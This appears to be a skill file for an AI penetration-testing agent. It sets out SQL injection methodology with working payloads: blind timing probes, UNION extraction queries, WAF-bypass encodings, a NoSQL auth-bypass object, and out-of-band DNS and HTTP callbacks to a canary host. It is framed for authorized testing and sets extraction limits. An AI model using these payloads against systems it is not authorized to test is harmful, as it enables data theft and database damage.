---
name: sqli
description: "Invoke this skill when the task is authorized offensive testing for SQL injection: error-based, boolean/time-based blind, UNION-based, second-order, and out-of-band exfiltration, across MySQL/MariaDB, PostgreSQL, MSSQL, Oracle and SQLite, including WAF-bypass encodings and NoSQL-adjacent operator injection. Use it to identify the injection context, confirm with a deterministic signal, then extract or prove impact with minimal, reproducible queries."
---

# SQL injection: context, confirmation, extraction

A database error or a slow response is a lead; **a boolean condition you controlled that changed the answer, or data you extracted that you did not already know**, is the finding. The impact oracle (`agent/impact_oracle.go`, `judgeSQLi`) deterministically refuses an "SQL injection" claim whose cited proof shows no database-class error or comparable boolean/structural difference, so report only what this run actually confirmed, with the exchanges that show it.

## Step 1: find the injection point and its context

Test every parameter that reaches a query, not only obvious ones: path segments, header values the backend logs or filters by (`X-Forwarded-For`, `User-Agent`, `Referer`), JSON body fields, GraphQL arguments, sort/order/filter parameters, and anything used in a "forgot password"/search/report feature.

- **Numeric context** (`id=1`): no quote needed. Probe with `id=1-0` (should answer identically to `id=1`) vs `id=1-1` (should differ, or 404/empty).
- **String context** (`name='x'`): needs a quote to break out. Probe `name=x'` for an error, `name=x''` (escaped quote, should look like it didn't break) vs the single-quote probe.
- **Identifier context** (the input names a column or table, rare but present in dynamic report-builder features): a single quote does nothing; back-ticks (MySQL) or double quotes (Postgres/Oracle identifiers) are the breakout character, and the payload space is query structure, not string content.
- **LIKE-clause context** (search boxes): `%` and `_` are already special to `LIKE`; an SQLi probe here still needs the normal quote-breakout, but also test whether the `%`/`_` wildcards are escaped, as that signals how the input is concatenated.
- Note the suspected backend engine before choosing a payload: response headers, error message wording, default port behavior, and ORM clues (Rails/Postgres, Laravel/MySQL, ASP.NET/MSSQL) decided from `codeaudit`/tech-fingerprint facts narrow the comment syntax and functions below.

## Step 2: confirm with the cheapest deterministic signal first

Prefer, in this order, because each is cheaper to verify and harder to be a false positive than the next:

1. **Error-based.** A single quote produces a database-specific syntax error (`unclosed quotation mark`, `unterminated quoted string`, `ORA-00933`, `SQLite3::SQLException`) where the unmodified baseline parameter does not. This is the strongest single-request signal — the impact oracle accepts it directly on a 500+ status with database error wording, with no further proof needed.
2. **Boolean-based.** Pair `AND 1=1` (or the engine equivalent) against `AND 1=2` on the same otherwise-identical request: a true condition returns the original content/count, a false one returns different content, an empty result, or a different status — and a plain, unmodified baseline must also match the true-condition answer (so the oracle doesn't accept a page that always errors as "different").
3. **UNION-based.** Once you know the column count (`ORDER BY n` incrementing until it errors, or `UNION SELECT NULL,NULL,...` incrementing), align types (a `UNION SELECT NULL,username,NULL FROM users--` style probe) to get the database to place real data into a rendered field. Give the finding the single query that proves it, not the enumeration steps.
4. **Time-based blind**, only when 1–3 produce nothing because the response never varies and nothing is reflected: compare a baseline (`AND 1=1`) against a delay payload (`AND IF(1=1,SLEEP(5),0)` MySQL; `AND 1=(SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE 1 END)` Postgres; `;WAITFOR DELAY '0:0:5'--` MSSQL; `AND 1=1 AND (SELECT COUNT(*) FROM ALL_USERS t1,ALL_USERS t2,ALL_USERS t3)>0` as an Oracle CPU-time alternative to sleep where it's restricted). Always pair with a `1=0` false-delay control on the same request shape, and measure against a repeated plain baseline, since network jitter alone produces false positives on a single timed request — the oracle's quiet-class handling expects this control pair; state both timings in evidence.
5. **Out-of-band**, only when blind-in-band produces nothing (a fully async/queued write path, or the response channel is detached from the query). Allocate a `dnslog` canary first, then trigger a DNS/HTTP lookup from the database process: `EXEC master..xp_dirtree '\\<canary>.<dnslog>\x'` or `EXEC master..xp_fileexist` (MSSQL), `UTL_HTTP.request('http://<canary>.<dnslog>/x')` or `UTL_INADDR.get_host_address('<canary>.<dnslog>')` (Oracle), a crafted `LOAD_FILE('\\\\<canary>.<dnslog>\\x')` UNC path (MySQL, only where `secure_file_priv` and OS allow it). A confirmed `dnslog` hit is zero-false-positive proof of execution — treat it like the `ai-app-security` skill's OOB proof bar.

Confirm the **engine-identifying marker** alongside the boolean/time signal whenever possible (`@@version`, `version()`, `sqlite_version()`) — it upgrades the finding's proof-of-exploitation level from structural manipulation to actual data extracted (see `finding-evidence`'s `poe_level`), and it is required to pick correct extraction syntax next.

## Step 3: extraction, minimal and engine-correct

Extract only what proves impact — the database version/user/current database name is normally enough proof-of-exploitation; do not dump full tables of real user data. Engine-specific information-schema queries:

| Engine | Current user / version | List databases | List tables | List columns | Comment |
|---|---|---|---|---|---|
| MySQL/MariaDB | `SELECT @@version, current_user()` | `SELECT schema_name FROM information_schema.schemata` | `SELECT table_name FROM information_schema.tables WHERE table_schema=database()` | `SELECT column_name FROM information_schema.columns WHERE table_name='x'` | `-- ` (needs trailing space) or `#` |
| PostgreSQL | `SELECT version(), current_user` | `SELECT datname FROM pg_database` | `SELECT tablename FROM pg_tables WHERE schemaname='public'` | `SELECT column_name FROM information_schema.columns WHERE table_name='x'` | `--` |
| MSSQL | `SELECT @@version, SYSTEM_USER` | `SELECT name FROM sys.databases` | `SELECT name FROM sys.tables` | `SELECT name FROM sys.columns WHERE object_id=OBJECT_ID('x')` | `--` or `/*...*/`; stack queries with `;` often work |
| Oracle | `SELECT banner FROM v$version` / `SELECT user FROM dual` (every query needs a `FROM`; use `dual`) | `SELECT username FROM all_users` | `SELECT table_name FROM all_tables` | `SELECT column_name FROM all_tab_columns WHERE table_name='X'` (uppercase names) | `--` |
| SQLite | `SELECT sqlite_version()` | n/a (single file) | `SELECT name FROM sqlite_master WHERE type='table'` | `SELECT sql FROM sqlite_master WHERE name='x'` | `--` |

For blind extraction (boolean or time), extract one character at a time with a binary-search condition (`SUBSTRING((SELECT ...),n,1) > 'm'`) rather than a linear guess — state the number of requests actually needed in evidence, since this is the technique most likely to collide with a program's rate limit; check the `api-security`/program-policy boundary before running more than a handful of characters, and prefer proving the mechanism (one extracted character, or the version string) over a full extraction.

## Step 4: WAF and filter bypass — the same differential approach as `xss`

A keyword blocklist (`UNION`, `SELECT`, `OR`, quotes) is evaded by not matching the blocklist's exact string while the database parser still accepts the input:

- **Case and inline comments:** `UNION/**/SELECT`, `UnIoN SeLeCt`, `/*!50000SELECT*/` (MySQL version-gated comment, executes on matching or lower versions, invisible to engines that don't specifically parse it).
- **Whitespace alternatives:** a space is often blocked while a newline, tab, or parenthesis is not: `UNION(SELECT(1),(2))` needs no spaces at all in MySQL.
- **Equivalent operators:** `OR 1=1` blocked → `OR 2>1`, `OR 'a'='a'`, `OR true` (Postgres/MySQL booleans), or drop the keyword entirely with `' OR 1=1 LIMIT 1-- ` restructured as `'||(SELECT 1)--` style string-concatenation injection.
- **Encoding:** double URL-encoding (`%2527` for a quote when the stack decodes twice), unicode normalization quirks the backend decodes before the WAF re-checks, or shifting the payload into a header/cookie the WAF inspects less strictly than the body.
- **When the target returns 403/406 specifically on the injection payload** (not a generic error), don't hand-iterate encodings: use `RawHTTP` with `waf_differential {benign_baseline, blocked_probe}` exactly as in the `xss` skill — it is engine-agnostic and reports which of its 24 bounded variants (charset conversion, chunked/multipart framing, HPP ordering) the WAF lets through while the origin still processes the request, turning the bypass search into one recorded, reproducible call.
- **Second-order injection:** the payload is stored unescaped during one request (a profile name, a display field) and only becomes dangerous when a *different* feature later concatenates it into a query (an admin report, a search index rebuild, a username used in a raw query elsewhere). Trace stored strings forward to every place they are later read, not just where they were written; prove it by triggering the second feature and observing the same signal as Step 2.

## NoSQL-adjacent operator injection (MongoDB and similar)

Not classic SQL, but the same family of trust confusion and worth checking wherever a JSON body feeds a document-store query: a parameter the backend expects as a plain string, submitted instead as a JSON object (`{"username":{"$ne":null},"password":{"$ne":null}}` for an auth-bypass probe, or `{"$gt":""}` on a field compared with `$where`/`$regex`) changes the query's operator semantics. Confirm with the same boolean-pair approach as Step 2 (a condition that should be false vs. one that should be true), never by assuming a `$ne` payload worked just because the request didn't error.

## Boundaries

- Extraction stops at proof of impact (version, current user, one row/column demonstrating cross-tenant or privileged data) — never dump full tables, credential tables, or payment data.
- Blind/time-based extraction is rate-limited by the program's written budget; state the request count used and prefer proving the primitive over completing a full extraction.
- A stacked-query or write/DDL payload (`;DROP`, `;UPDATE`, `;INSERT`) is tested only against objects created for the engagement, never on shared production data, and only where the program's impact budget explicitly allows destructive proof.
- OOB callbacks use the ARTEX `dnslog` tool, never a public callback service — see the `ai-app-security` skill's DNSLog/OAST policy, which applies identically here.

## Reporting bar

Cite the exchange(s) that show the engine-specific error, the matched boolean/time pair (both the true and false condition, plus an unmodified baseline for the boolean case), the `dnslog` callback record for OOB, or the extracted value that you did not already know. The impact oracle checks SQLi claims deterministically (`judgeSQLi`): a 500+ answer with recognizable database error wording is accepted outright; anything else needs the comparable pair. A single unexplained delay with no false-condition control, or a generic 500 with no database wording, stays a fact, not a finding.

## References

- PortSwigger Web Security Academy, SQL injection: the context taxonomy and cheat sheet this skill's Steps 1–3 follow, including the engine-specific syntax table.
- OWASP Testing Guide (WSTG-INPV-05), SQL Injection: blind/time-based methodology in Step 2.
- NoSQL injection (OWASP), the operator-injection pattern in the NoSQL section above.
